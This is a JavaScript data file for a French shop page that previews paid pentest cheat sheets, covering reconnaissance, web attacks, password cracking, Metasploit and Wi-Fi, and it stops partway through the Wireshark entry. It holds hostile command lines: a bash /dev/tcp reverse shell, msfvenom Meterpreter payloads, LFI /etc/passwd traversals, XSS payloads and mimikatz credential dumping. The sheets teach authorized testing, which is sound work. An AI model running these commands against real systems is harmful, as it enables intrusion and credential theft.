(function () {
  // ---------- Configuration boutique ----------
  // Remplace par l'URL Payhip du pack quand elle existe.
  var SHOP_URL = (function () {
    var b = document.getElementById("buy-pack"), u = b && b.getAttribute("data-stripe") || "";
    var ok = /^https:\/\/buy\.stripe\.com\//.test(u);
    if (b) {
      if (ok) { b.href = u; b.target = "_blank"; }
      else { b.setAttribute("aria-disabled", "true"); b.textContent = "pack · bientôt"; }
    }
    return ok ? u : null;
  })();   // URL Payhip du pack (à renseigner quand elle existe) ; null = « bientôt disponible »
  var MOBILE = window.matchMedia("(max-width: 760px)");

  // ---------- Données ----------
  var FS = {
    "LISEZMOI.txt": { txt: "SYNCWAVS : docs & cheat sheets\n\nAperçu gratuit en français. 32 fiches, usage légal seulement.\nLe pack complet = 32 PDF + le coffre Obsidian.\nN'utilise ces techniques que sur des systèmes autorisés.", desc: "Lis d'abord, c'est court." },
    "00-fondations": { dir: true, children: {
      "bash-pentesters.md": { title: "Bash & Ligne de Commande — Pentesters", tags: "#cybersecurite #pentest #bash",
        desc: "Boîte à outils Bash pour le pentest :",
        sections: [ { h: "Résumé", code: "Boîte à outils Bash pour le pentest : navigation et recherche de fichiers, manipulation de texte (grep/awk/sed/cut/sort), redirections et pipes, boucles one-liner, traitement de listes (IP, sous-domaines, hashes) et petits scripts d'automatisation. L'objectif : transformer des sorties d'outils en données exploitables sans quitter le terminal." }, { h: "Concepts clés", code: "• Tout est flux : stdin (0), stdout (1), stderr (2) → redirige avec >, >>, 2>, &>.\n• Pipe | : la sortie d'une commande devient l'entrée de la suivante.\n• Substitution : $(commande) injecte un résultat ; <(commande) crée un fichier temporaire.\n• Globbing & quoting : protéger les variables avec des guillemets \"$var\" évite les surprises." }, { h: "Aperçu · 1 commande", code: "find / -perm -4000 -type f 2>/dev/null     # binaires SUID (privesc)\nfind . -name \"*.conf\" -mtime -7            # modifiés < 7 jours\ngrep -rinE \"pass(word)?=\" /etc 2>/dev/null # secrets en clair\nlocate wordlist                            # recherche rapide (updatedb)" } ] },
      "kali-linux-essentiels.md": { title: "Kali Linux — Essentiels", tags: "#cybersecurite #pentest #kali",
        desc: "Fiche de référence pour prendre en main Kali Linux comme plateforme de test d'intrusion :",
        sections: [ { h: "Résumé", code: "Fiche de référence pour prendre en main Kali Linux comme plateforme de test d'intrusion : gestion des paquets et des dépôts, services (SSH, PostgreSQL pour Metasploit), gestion des outils (kali-tweaks, metapackages), persistance USB, et bonnes pratiques d'hygiène (mises à jour, snapshots, non-root). Pensée pour un usage en VM ou en machine dédiée, dans un cadre autorisé." }, { h: "Concepts clés", code: "• Rolling release : Kali est en mise à jour continue → apt update && apt full-upgrade régulier.\n• Non-root par défaut : depuis 2020, Kali utilise un utilisateur standard + sudo.\n• Metapackages : groupes d'outils (kali-linux-default, kali-tools-web, kali-tools-wireless, kali-tools-top10).\n• Dépôt unique officiel : http://http.kali.org/kali kali-rolling main non-free contrib. Ne jamais ajouter de dépôts tiers non fiables.\n• kali-tweaks : outil TUI pour activer metapackages, shell, réseau." }, { h: "Aperçu · 1 commande", code: "# Mise à jour complète du système\nsudo apt update && sudo apt full-upgrade -y\n\n# Rechercher / installer / purger un outil\napt search gobuster\nsudo apt install -y seclists" } ] },
      "reseau-fondamentaux.md": { title: "Réseau — Fondamentaux", tags: "#cybersecurite #pentest #reseau",
        desc: "Les bases réseau indispensables au pentest :",
        sections: [ { h: "Résumé", code: "Les bases réseau indispensables au pentest : modèle TCP/IP, adressage et sous-réseaux (CIDR), ports et services courants, protocoles clés (DNS, DHCP, ARP, ICMP, HTTP/S), et les commandes de diagnostic sous Linux. Socle nécessaire avant le scanning, le pivoting et l'analyse de trafic." }, { h: "Concepts clés", code: "• Modèle TCP/IP : Accès réseau → Internet (IP) → Transport (TCP/UDP) → Application (HTTP, DNS…).\n• TCP vs UDP : TCP = connecté, fiable (handshake SYN/SYN-ACK/ACK) ; UDP = sans connexion, rapide (DNS, DHCP).\n• CIDR : /24 = 256 adresses (254 utilisables), /16 = 65 536. Le masque dit combien de bits sont le réseau.\n• Ports : 0–1023 « well-known », 1024–49151 enregistrés, 49152+ éphémères.\n• Privé (RFC1918) : 10.0.0.0/8, 172.16.0.0/12, 192.168.0.0/16." }, { h: "Aperçu · 1 commande", code: "/30  -> 4 adr   (2 hôtes)        /26 -> 64 adr  (62 hôtes)\n/29  -> 8 adr   (6 hôtes)        /24 -> 256 adr (254 hôtes)\n/28  -> 16 adr  (14 hôtes)       /16 -> 65 536 adr\n/27  -> 32 adr  (30 hôtes)        /8 -> 16 777 216 adr" } ] }
    } },
    "01-reconnaissance": { dir: true, children: {
      "dns-enumeration.md": { title: "Énumération DNS & Sous-domaines", tags: "#cybersecurite #pentest #dns",
        desc: "Techniques et outils pour cartographier la surface DNS d'une cible :",
        sections: [ { h: "Résumé", code: "Techniques et outils pour cartographier la surface DNS d'une cible : interrogation d'enregistrements, test de transfert de zone (AXFR), énumération de sous-domaines (brute force, dictionnaires, sources passives), et résolution en masse. Étape de reconnaissance qui révèle serveurs, services et points d'entrée oubliés. À réaliser uniquement dans le périmètre autorisé." }, { h: "Concepts clés", code: "• Enregistrements : A/AAAA (IP), MX (mail), NS (serveurs de noms), TXT (SPF/DKIM/vérifs), CNAME (alias), PTR (inverse), SOA (autorité).\n• AXFR : un serveur DNS mal configuré peut livrer toute sa zone → jackpot de reconnaissance.\n• Actif vs passif : le brute force DNS (actif) touche la cible ; les sources passives (certificats, moteurs) non.\n• CT logs : les certificats TLS publics (Certificate Transparency) révèlent énormément de sous-domaines." }, { h: "Aperçu · 1 commande", code: "dig example.com A +short\ndig example.com MX\ndig example.com NS +short\ndig example.com TXT\ndig -x 192.0.2.10              # résolution inverse (PTR)\ndig example.com ANY            # souvent limité aujourd'hui" } ] },
      "osint-resource-list.md": { title: "OSINT — Liste de ressources", tags: "#cybersecurite #osint #reconnaissance",
        desc: "Liste curatée d'environ 105 pages de ressources OSINT (renseignement en sources ouvertes) de.",
        sections: [ { h: "Résumé", code: "Liste curatée d'environ 105 pages de ressources OSINT (renseignement en sources ouvertes) de. Elle recense des moteurs de recherche (orientés vie privée, généralistes, spécialisés, de connaissances), des outils de recherche web par pays et par région, des outils de recherche spécialisés (académique, données, médias, code, emploi, archives, presse, paste sites), des réseaux sociaux et des outils de recherche de fichiers. Note : ce résumé couvre la structure du document ; le détail des sites n'est pas extrait ici." }, { h: "Concepts clés", code: "• OSINT : collecte et analyse d'informations accessibles publiquement.\n• Pivot par zone géographique : chercher selon le pays ciblé, en utilisant les moteurs locaux.\n• Sources en cascade : un moteur de recherche → archives → réseaux sociaux → paste sites.\n• Éthique : le document rappelle un usage responsable et légal." } ] }
    } },
    "02-scanning-enumeration": { dir: true, children: {
      "enumeration-services.md": { title: "Énumération de Services — SMB · SNMP · SMTP · NFS", tags: "#cybersecurite #pentest #enumeration",
        desc: "Après le scan de ports, l'énumération approfondit chaque service exposé pour en tirer…",
        sections: [ { h: "Résumé", code: "Après le scan de ports, l'énumération approfondit chaque service exposé pour en tirer utilisateurs, partages, versions et mauvaises configurations. Cette fiche couvre les cibles classiques : SMB (445), SNMP (161/UDP), SMTP (25) et NFS (2049). L'énumération est la phase la plus rentable d'un pentest. À réaliser dans le périmètre autorisé." }, { h: "Concepts clés", code: "• Énumération = détails : versions, comptes, partages, droits → chemins d'attaque.\n• SMB null session : certains serveurs répondent sans authentification.\n• SNMP community : souvent public (lecture) / private (écriture) par défaut.\n• UDP = patience : SNMP est en UDP, les scans sont plus lents et moins fiables." }, { h: "Aperçu · 1 commande", code: "# Vue d'ensemble (utilisateurs, partages, OS, politique mdp)\nenum4linux -a 10.0.0.10\nenum4linux-ng -A 10.0.0.10\n\n# Lister les partages\nsmbclient -L //10.0.0.10/ -N              # -N = session nulle" } ] },
      "netcat-ncat.md": { title: "Netcat & Ncat — Cheat Sheet", tags: "#cybersecurite #pentest #netcat",
        desc: "Le « couteau suisse TCP/IP » :",
        sections: [ { h: "Résumé", code: "Le « couteau suisse TCP/IP » : Netcat (nc) et son successeur Ncat (projet Nmap, avec SSL/proxy). Lecture de bannières, écoute et connexion, transfert de fichiers, chat, scan de ports léger, et bind/reverse shells. Outil de base pour tester un service, exfiltrer un fichier ou catcher un shell. Usage en environnement autorisé uniquement." }, { h: "Concepts clés", code: "• Listener vs client : -l met nc en écoute ; sans -l, il se connecte.\n• Flags utiles : -n (pas de DNS), -v (verbeux), -p (port), -w (timeout), -u (UDP), -k (Ncat : garder le listener ouvert).\n• Ncat ≥ nc : ajoute --ssl, --proxy, --exec, et reste stable multi-connexions.\n• Reverse > bind : un reverse shell sort de la cible → franchit mieux NAT/pare-feu entrant." }, { h: "Aperçu · 1 commande", code: "# Bannière d'un service\nnc -nv 10.0.0.10 22\nnc -nv 10.0.0.10 25        # SMTP: puis HELO, MAIL FROM...\n\n# Requête HTTP manuelle\nprintf 'GET / HTTP/1.0\\r\\n\\r\\n' | nc 10.0.0.10 80" } ] },
      "nmap-cheat-sheet.md": { title: "Nmap — Cheat Sheet", tags: "#cybersecurite #pentest #nmap",
        desc: "Nmap est l'outil central de découverte réseau et de scan de ports :",
        sections: [ { h: "Résumé", code: "Nmap est l'outil central de découverte réseau et de scan de ports : il identifie hôtes vivants, ports ouverts, versions de services, OS, et exécute des scripts d'énumération et de détection de vulnérabilités (NSE). Cette fiche couvre les types de scan, le timing, la détection de version/OS, le moteur de scripts et les techniques d'évasion. Scanner uniquement des cibles autorisées." }, { h: "Concepts clés", code: "• SYN scan (-sS) : rapide et discret (semi-ouvert), nécessite root.\n• Connect scan (-sT) : handshake complet, sans root, plus bruyant.\n• UDP (-sU) : lent mais indispensable (DNS, SNMP, DHCP).\n• Timing -T0→-T5 : T0 paranoïaque (IDS), T4 rapide (LAN), T5 agressif.\n• NSE : scripts classés par catégories (default, safe, vuln, auth, brute)." }, { h: "Aperçu · 1 commande", code: "nmap -sn 10.0.0.0/24                 # ping sweep (pas de scan de ports)\nnmap -sn -PE -PP -PS21,22,80,443 10.0.0.0/24   # probes variés\nnmap -Pn 10.0.0.10                   # ignorer le ping (hôte \"mort\" mais vivant)\nnmap -iL hosts.txt                   # cibles depuis un fichier" } ] }
    } },
    "03-analyse-vulnerabilites": { dir: true, children: {
      "nessus.md": { title: "Nessus — Cheat Sheet", tags: "#cybersecurite #pentest #nessus",
        desc: "Nessus (Tenable) est un scanner de vulnérabilités de référence :",
        sections: [ { h: "Résumé", code: "Nessus (Tenable) est un scanner de vulnérabilités de référence : il identifie services, CVE, mauvaises configurations et manques de correctifs. Cette fiche couvre l'installation, la création et le réglage d'un scan, les politiques, le scan authentifié (bien plus complet) et l'exploitation des résultats. Scanner uniquement des systèmes autorisés." }, { h: "Concepts clés", code: "• Scan authentifié : avec des identifiants (SSH/SMB), Nessus voit les correctifs manquants → résultats bien plus précis et moins de faux positifs.\n• Plugins : chaque test est un plugin (famille par service/OS). À tenir à jour.\n• Policies / templates : modèles de scan réutilisables (Basic Network, Advanced, Web App).\n• Sévérité ≠ exploitabilité : un « Critical » doit être vérifié manuellement avant d'être exploité ou rapporté." }, { h: "Aperçu · 1 commande", code: "# Installer le paquet .deb puis\nsudo systemctl start nessusd\nsudo systemctl enable nessusd\n# Interface web :\n#   https://127.0.0.1:8834\n# Mise à jour des plugins (automatique au 1er lancement)" } ] }
    } },
    "04-web": { dir: true, children: {
      "brute-force-repertoires.md": { title: "Brute Force de Répertoires — gobuster · ffuf · dirb", tags: "#cybersecurite #pentest #fuzzing",
        desc: "La découverte de contenu (content discovery) révèle répertoires, fichiers et points d'API non…",
        sections: [ { h: "Résumé", code: "La découverte de contenu (content discovery) révèle répertoires, fichiers et points d'API non liés : pages d'admin, sauvegardes, fichiers de config, endpoints cachés. Cette fiche couvre gobuster, ffuf et dirb/dirbuster, le choix des wordlists, le filtrage des réponses et le fuzzing de paramètres. À réaliser sur des cibles autorisées." }, { h: "Concepts clés", code: "• Wordlist = résultat : la qualité de la liste détermine ce qu'on trouve (SecLists).\n• Codes HTTP : 200 existe, 301/302 redirige, 403 existe mais interdit (intéressant), 404 absent.\n• Filtrer sur le code (-fc), la taille (-fs), les mots/lignes pour éliminer les faux positifs.\n• FUZZ : ffuf remplace le mot-clé FUZZ par chaque entrée de la wordlist." }, { h: "Aperçu · 1 commande", code: "# Répertoires\ngobuster dir -u http://example.com -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt -t 50\n\n# Avec extensions et codes d'état\ngobuster dir -u http://example.com -w wordlist.txt -x php,txt,bak,zip -s 200,204,301,302,307,401,403" } ] },
      "burp-suite.md": { title: "Burp Suite — Cheat Sheet", tags: "#cybersecurite #pentest #burp",
        desc: "Burp Suite est le proxy d'interception de référence pour le test d'applications web :",
        sections: [ { h: "Résumé", code: "Burp Suite est le proxy d'interception de référence pour le test d'applications web : il capture, modifie et rejoue le trafic HTTP(S). Cette fiche couvre la configuration du proxy et du certificat, les modules clés (Proxy, Repeater, Intruder, Decoder, Comparer), les types d'attaque Intruder et les extensions utiles. À utiliser uniquement sur des applications autorisées." }, { h: "Concepts clés", code: "• Proxy MITM : Burp s'intercale entre le navigateur et le serveur (par défaut 127.0.0.1:8080).\n• Scope : définir le périmètre évite de capturer tout l'Internet et cadre les outils.\n• Repeater = manuel, précis ; Intruder = automatisé, répétitif.\n• Community vs Pro : Intruder bridé (throttling) et pas de scanner actif en Community." }, { h: "Aperçu · 1 commande", code: "1. Proxy > Options : listener 127.0.0.1:8080\n2. Navigateur : proxy HTTP(S) -> 127.0.0.1:8080 (ou extension FoxyProxy)\n3. Certificat CA : visiter http://burp -> \"CA Certificate\" -> importer dans le navigateur\n4. Target > Scope : ajouter le domaine cible ; \"Proxy > Intercept\" ON/OFF selon besoin" } ] },
      "injection-sql-sqlmap.md": { title: "Injection SQL & SQLMap — Cheat Sheet", tags: "#cybersecurite #pentest #sqli",
        desc: "L'injection SQL (SQLi) exploite une requête mal assainie pour détourner la base de données :",
        sections: [ { h: "Résumé", code: "L'injection SQL (SQLi) exploite une requête mal assainie pour détourner la base de données : contournement d'authentification, extraction de données, parfois RCE. Cette fiche couvre les types de SQLi, la détection manuelle, les payloads de base et l'automatisation avec SQLMap. À tester uniquement sur des applications autorisées." }, { h: "Concepts clés", code: "• Types : *in-band* (UNION, error-based), *blind* (booléenne, temporelle), *out-of-band*.\n• Point d'injection : paramètres GET/POST, cookies, en-têtes, JSON.\n• Oracle de réponse : différence de page (booléen) ou de temps (sleep) = canal d'extraction.\n• Défense : requêtes paramétrées (prepared statements), ORM, allowlist — pas le filtrage naïf." }, { h: "Aperçu · 1 commande", code: "-- Provoquer une erreur / tester la rupture\n'         \"         `\n1'        1\"        \n1 AND 1=1     -- vrai  (page normale)\n1 AND 1=2     -- faux  (page différente) -> injection booléenne" } ] },
      "lfi-rfi-command-injection.md": { title: "LFI · RFI · Command Injection", tags: "#cybersecurite #pentest #lfi",
        desc: "Trois classes de failles liées à une entrée mal validée :",
        sections: [ { h: "Résumé", code: "Trois classes de failles liées à une entrée mal validée : LFI (inclusion de fichier local), RFI (inclusion de fichier distant) et Command Injection (exécution de commandes OS). Elles mènent à la lecture de fichiers sensibles, parfois à l'exécution de code à distance (RCE). Cette fiche donne payloads, techniques d'escalade et défenses. À tester uniquement sur des cibles autorisées." }, { h: "Concepts clés", code: "• LFI : l'app inclut un fichier du serveur selon un paramètre (?page=).\n• RFI : l'app inclut une URL distante (si allow_url_include est activé) → RCE directe.\n• Traversée : ../ pour remonter l'arborescence.\n• Command injection : un paramètre est passé à un shell → chaîner avec ;, |, &&,   ." }, { h: "Aperçu · 1 commande", code: "?page=../../../../etc/passwd\n?page=....//....//....//etc/passwd        (contournement de filtre ../)\n?page=../../../../etc/passwd%00           (null byte, vieux PHP)\n?page=..%2f..%2f..%2fetc%2fpasswd         (URL-encodé)\n\n# Fichiers Windows" } ] },
      "nikto-wpscan.md": { title: "Nikto & WPScan — Cheat Sheet", tags: "#cybersecurite #pentest #nikto",
        desc: "Deux scanners web complémentaires :",
        sections: [ { h: "Résumé", code: "Deux scanners web complémentaires : Nikto audite un serveur web (fichiers dangereux, mauvaises configs, en-têtes, versions), WPScan se spécialise dans WordPress (version, thèmes, plugins vulnérables, énumération d'utilisateurs, brute force). Cette fiche donne les commandes clés et l'interprétation. À utiliser sur des cibles autorisées." }, { h: "Concepts clés", code: "• Nikto = large et bruyant : balaye des milliers de signatures, facilement détecté par un IDS.\n• WPScan = spécialisé : base de vulnérabilités WP (API token gratuit pour les détails CVE).\n• Énumération WP : u (users), p (plugins), t (themes), vp/vt (vulnérables seulement).\n• Faux positifs : toujours confirmer manuellement avant de rapporter." }, { h: "Aperçu · 1 commande", code: "# Scan de base\nnikto -h http://example.com\n\n# HTTPS + port\nnikto -h https://example.com -p 443" } ] },
      "xss.md": { title: "XSS — Reflected · Stored · DOM", tags: "#cybersecurite #pentest #xss",
        desc: "Le Cross-Site Scripting (XSS) injecte du JavaScript exécuté dans le navigateur d'autres…",
        sections: [ { h: "Résumé", code: "Le Cross-Site Scripting (XSS) injecte du JavaScript exécuté dans le navigateur d'autres utilisateurs : vol de session, actions au nom de la victime, défiguration. Cette fiche distingue les trois types (reflected, stored, DOM), donne des payloads de test, les contextes d'injection et les contournements de filtres. À tester uniquement sur des applications autorisées." }, { h: "Concepts clés", code: "• Reflected : le payload revient dans la réponse immédiate (lien piégé).\n• Stored : le payload est enregistré (commentaire, profil) et frappe chaque visiteur.\n• DOM-based : l'injection se produit côté client via du JS manipulant le DOM, sans aller au serveur.\n• Le contexte décide du payload : HTML, attribut, <script>, URL, événement." }, { h: "Aperçu · 1 commande", code: "<script>alert(1)</script>\n<img src=x onerror=alert(1)>\n\"><script>alert(1)</script>\n'><img src=x onerror=alert(1)>\n<svg/onload=alert(1)>\njavascript:alert(1)" } ] }
    } },
    "05-mots-de-passe": { dir: true, children: {
      "hashcat-cheat-sheet.md": { title: "Hashcat — Cheat Sheet", tags: "#cybersecurite #pentest #hashcat",
        desc: "Aide-mémoire sur Hashcat, l'outil de cassage de hashes (mots de passe) le plus rapide, utilisé…",
        sections: [ { h: "Résumé", code: "Aide-mémoire sur Hashcat, l'outil de cassage de hashes (mots de passe) le plus rapide, utilisé en test d'intrusion. Couvre l'optimisation GPU, les attaques par dictionnaire, par force brute et par règles, les formats Linux, Windows, applicatifs, les archives, NTLM et Kerberoasting, ainsi que les techniques PRINCE et Purple Rain. Usage strictement autorisé uniquement." }, { h: "Concepts clés", code: "• Identification du type de hash : avant tout, identifier le format (hash-identifier, wiki Hashcat).\n• Options de performance : --force -O -w 4 --opencl-device-types 1,2 (forcer l'interface CUDA, optimiser pour mots de passe ≤ 32 caractères, charge « Insane », utiliser CPU + GPU).\n• Modes d'attaque (-a) : 0 dictionnaire, 3 force brute par masque.\n• Jeux de caractères : ?l minuscules, ?u majuscules, ?d chiffres, ?s spéciaux, ?a tous, ?b octets.\n• Règles : -r OneRuleToRuleThemAll.rule pour variantes de mots de passe.\n• Modes de hash fréquents :" }, { h: "Aperçu · 1 commande", code: "# Linux md5crypt avec rockyou\nhashcat --force -m 500 -a 0 -o found1.txt --remove puthasheshere.hash /usr/share/wordlists/rockyou.txt\n\n# Force brute 1 à 8 caractères (maj + min + chiffres)\nhashcat64 -m 500 hashes.txt -a 3 ?1?1?1?1?1?1?1?1 --increment -1 ?l?d?u" } ] },
      "hydra.md": { title: "Hydra — Cheat Sheet", tags: "#cybersecurite #pentest #hydra",
        desc: "Hydra est un outil de brute force en ligne (attaque les services vivants, pas des hashes…",
        sections: [ { h: "Résumé", code: "Hydra est un outil de brute force en ligne (attaque les services vivants, pas des hashes hors-ligne) : SSH, FTP, HTTP(S) form, RDP, SMB, et bien d'autres. Cette fiche couvre la syntaxe, les attaques par service, le brute force de formulaires web et les bonnes pratiques (throttling, listes ciblées). À utiliser uniquement sur des cibles autorisées." }, { h: "Concepts clés", code: "• Online vs offline : Hydra teste contre un service distant (lent, détectable) ; Hashcat/John cassent des hashes (rapide, hors-ligne).\n• -l/-L : un login / une liste ; -p/-P : un mot de passe / une liste.\n• -t : threads en parallèle (attention aux verrouillages et à la détection).\n• Condition d'échec : pour le web, il faut une chaîne qui identifie l'échec (F=) ou le succès (S=)." }, { h: "Aperçu · 1 commande", code: "hydra -l <user> -P <wordlist> <cible> <service> [options]\nhydra -L users.txt -P rockyou.txt 10.0.0.10 ssh -t 4" } ] },
      "john-the-ripper.md": { title: "John the Ripper — Cheat Sheet", tags: "#cybersecurite #pentest #john-the-ripper",
        desc: "Aide-mémoire sur John the Ripper (JtR), outil de cassage de mots de passe.",
        sections: [ { h: "Résumé", code: "Aide-mémoire sur John the Ripper (JtR), outil de cassage de mots de passe. Explique l'installation de la version Jumbo, les modes de cassage (wordlist, règles, incrémental, externe, masque, Markov, PRINCE), l'utilisation multi-GPU/CPU, la manipulation de wordlists, la gestion des sessions et le couplage avec crunch." }, { h: "Concepts clés", code: "• Installation : cloner la branche bleeding-jumbo, puis ./configure && make -s dans src/.\n• Modes de cassage :\n• Règles : Single, Wordlist, Extra, Jumbo.\n• Jeux incrémentaux : Lower (26), Alpha (52), Digits (10), Alnum (62). Charset personnalisé via --make-charset.\n• Multi-périphériques : --list=opencl-devices, --dev=0,1 --fork=2.\n• Sessions : --session=nom, --restore:nom, --show pour afficher les résultats (fichier john.pot)." }, { h: "Aperçu · 1 commande", code: "# Dictionnaire\n./john --wordlist=password.lst hashfile\n\n# Dictionnaire + règles simples\n./john --wordlist=password.lst --rules:Single hashfile" } ] },
      "wordlists.md": { title: "Génération de Wordlists — crunch · cewl · rockyou", tags: "#cybersecurite #pentest #wordlists",
        desc: "La qualité d'une attaque par dictionnaire dépend de la wordlist.",
        sections: [ { h: "Résumé", code: "La qualité d'une attaque par dictionnaire dépend de la wordlist. Cette fiche couvre les listes prêtes (rockyou, SecLists), la génération par motif (crunch), l'extraction de mots depuis un site cible (cewl), et le mutation/mangling (rules, hashcat --stdout). Objectif : produire des listes ciblées, plus efficaces que les listes génériques." }, { h: "Concepts clés", code: "• Ciblé > générique : une liste basée sur la cible (nom, produits, ville) bat souvent rockyou.\n• Masque vs dictionnaire : crunch génère par motif (force brute structurée), cewl par contenu.\n• Mangling : appliquer des règles (majuscule, @ pour a, année) démultiplie une liste.\n• Taille vs temps : une liste trop grande est inexploitable en ligne ; la garder ciblée." }, { h: "Aperçu · 1 commande", code: "/usr/share/wordlists/rockyou.txt            # (gunzip rockyou.txt.gz)\n/usr/share/seclists/                        # apt install seclists\n  Passwords/Common-Credentials/10-million-password-list-top-1000.txt\n  Usernames/top-usernames-shortlist.txt\n  Discovery/Web-Content/common.txt" } ] }
    } },
    "06-exploitation": { dir: true, children: {
      "metasploit-cheat-sheet.md": { title: "Metasploit — Cheat Sheet", tags: "#cybersecurite #pentest #metasploit",
        desc: "Référence sur Metasploit Framework :",
        sections: [ { h: "Résumé", code: "Référence sur Metasploit Framework : installation, gestion des sessions, handlers, génération de payloads avec msfvenom, commandes Meterpreter (fichiers, mimikatz, persistance, port forwarding), pass-the-hash via PsExec, proxy SOCKS et scripts .rc. Usage uniquement dans un cadre légal et autorisé." }, { h: "Concepts clés", code: "• Sessions : sessions (liste), sessions -i ID (interagir), sessions -u (upgrade vers Meterpreter), CTRL+Z (mettre en arrière-plan).\n• Exploit handler : use exploit/multi/handler, set PAYLOAD, set LHOST, set LPORT, set ExitOnSession false (le handler reste actif si la session tombe).\n• msfvenom : génération de payloads par plateforme (.exe, .elf, .php, .jsp, .war, .aspx, .py, .sh, .pl).\n• Meterpreter : getuid, getsystem, upload, download, portfwd add, execute -H -i -c -m -d, run packetrecorder.\n• Mimikatz : load mimikatz, samdump::hashes, sekurlsa::logonPasswords full.\n• Persistance : run persistence -U -p 4242 (au logon), -S (boot SYSTEM), -X (au démarrage)." }, { h: "Aperçu · 1 commande", code: "# Payload Windows Meterpreter\nmsfvenom -p windows/meterpreter/reverse_tcp LHOST=\"10.10.10.110\" LPORT=4242 -f exe > shell.exe\n\n# Handler\nuse exploit/multi/handler\nset PAYLOAD windows/meterpreter/reverse_https" } ] },
      "msfvenom.md": { title: "msfvenom — Génération de Payloads", tags: "#cybersecurite #pentest #msfvenom",
        desc: "msfvenom génère des payloads autonomes (exécutables, scripts, web shells) pour obtenir un…",
        sections: [ { h: "Résumé", code: "msfvenom génère des payloads autonomes (exécutables, scripts, web shells) pour obtenir un accès distant, dans tous les formats et pour toutes les plateformes. Cette fiche couvre la syntaxe, les payloads par OS/format, les encodeurs, les formats web et la réception via le handler Metasploit. À utiliser uniquement dans un cadre de test autorisé." }, { h: "Concepts clés", code: "• -p payload, -f format, -o sortie ; LHOST/LPORT = l'écouteur de l'attaquant.\n• Staged (/) vs stageless (_) : windows/meterpreter/reverse_tcp (staged) vs windows/meterpreter_reverse_tcp (stageless, plus gros, plus robuste).\n• Lister : msfvenom --list payloads|formats|encoders.\n• Encodeurs ≠ AV bypass fiable : ils changent la signature mais ne suffisent plus contre les AV modernes." }, { h: "Aperçu · 1 commande", code: "msfvenom -p <payload> LHOST=10.0.0.1 LPORT=4444 -f <format> -o <sortie>\nmsfvenom --list payloads | grep windows" } ] },
      "reverse-shell-cheat-sheet.md": { title: "Reverse Shells — Cheat Sheet", tags: "#cybersecurite #pentest #reverse-shell",
        desc: "Aide-mémoire regroupant des reverse shells (shell inversé :",
        sections: [ { h: "Résumé", code: "Aide-mémoire regroupant des reverse shells (shell inversé : la cible se connecte à l'attaquant) dans de nombreux langages et environnements (Bash, Python, PHP, Ruby, Perl, PowerShell, Java, Go, Rust, Lua, Node.js, Netcat, socat, OpenSSL). Couvre aussi l'obtention d'un TTY interactif et les solutions pour stabiliser un shell. Usage uniquement sur des systèmes autorisés." }, { h: "Concepts clés", code: "• Principe : l'attaquant écoute (nc -lvnp PORT) ; la cible ouvre la connexion sortante, ce qui contourne souvent les pare-feux entrants.\n• Variantes par protocole : TCP (majoritaire), UDP (nc -u, ncat --udp), TLS (OpenSSL, ncat --ssl), TLS-PSK (sans certificat).\n• Par environnement :\n• Linux : Bash, Perl, Python, Netcat (traditional, OpenBSD via FIFO, BusyBox), socat, Lua, Ruby, Awk\n• Windows : PowerShell, Python 2/3, nc, ConPtyShell (shell interactif via pseudo-console)\n• Web : PHP, JSP/WAR, ASP (via msfvenom), NodeJS, OGNL" }, { h: "Aperçu · 1 commande", code: "# Écouteur (attaquant)\nnc -lvnp 4242\n\n# Bash TCP (cible)\nbash -i >& /dev/tcp/10.0.0.1/4242 0>&1" } ] }
    } },
    "07-reseau-wifi": { dir: true, children: {
      "aircrack-wifi.md": { title: "Aircrack-ng & Audit Wi-Fi", tags: "#cybersecurite #pentest #wifi",
        desc: "La suite aircrack-ng permet d'auditer les réseaux Wi-Fi :",
        sections: [ { h: "Résumé", code: "La suite aircrack-ng permet d'auditer les réseaux Wi-Fi : passage en mode moniteur, capture de trafic, capture du handshake WPA/WPA2 (avec déauthentification), puis cassage hors-ligne de la clé. Cette fiche couvre le flux complet et l'Evil Twin. À réaliser uniquement sur ton propre réseau ou avec autorisation écrite — l'écoute Wi-Fi non autorisée est illégale." }, { h: "Concepts clés", code: "• Mode moniteur : la carte capture tout le trafic radio, pas seulement le sien.\n• Handshake 4-way (EAPOL) : échangé à la connexion d'un client ; il suffit à tenter le cassage hors-ligne.\n• Déauth : forcer un client à se reconnecter pour capturer le handshake.\n• WPA/WPA2-PSK : seul le dictionnaire marche (pas de faille directe) → force de la passphrase = tout." }, { h: "Aperçu · 1 commande", code: "# 1) Interfaces et mode moniteur\nsudo airmon-ng\nsudo airmon-ng check kill           # couper les process gênants\nsudo airmon-ng start wlan0          # -> wlan0mon\n\n# 2) Repérer les réseaux" } ] },
      "mitm-arp-spoofing.md": { title: "MITM & ARP Spoofing", tags: "#cybersecurite #pentest #mitm",
        desc: "L'attaque Man-in-the-Middle (MITM) place l'auditeur entre deux hôtes pour intercepter ou…",
        sections: [ { h: "Résumé", code: "L'attaque Man-in-the-Middle (MITM) place l'auditeur entre deux hôtes pour intercepter ou altérer le trafic. Sur un LAN, l'ARP spoofing est la technique classique : empoisonner le cache ARP pour détourner les flux. Cette fiche couvre bettercap, ettercap et arpspoof, la capture et les défenses. À réaliser uniquement sur un réseau autorisé — intercepter le trafic d'autrui est illégal." }, { h: "Concepts clés", code: "• ARP sans auth : n'importe qui peut prétendre être la passerelle → détournement.\n• IP forwarding : à activer, sinon on coupe la victime (DoS au lieu de MITM).\n• bettercap = framework moderne tout-en-un (sniff, spoof, proxy, caplets).\n• SSL/TLS protège le contenu : le MITM voit le flux mais pas le clair HTTPS (sauf erreur de l'utilisateur)." }, { h: "Aperçu · 1 commande", code: "# Activer le routage (sinon la victime perd le réseau)\necho 1 | sudo tee /proc/sys/net/ipv4/ip_forward\n\n# Repérer passerelle et cible\nip r              # passerelle\nsudo arp-scan --localnet" } ] },
      "wireshark-cheat-sheet.md": { title: "Wireshark — Cheat Sheet", tags: "#cybersecurite #pentest #wireshark",
        desc: "Aide-mémoire opérationnel pour Wireshark et tshark :",
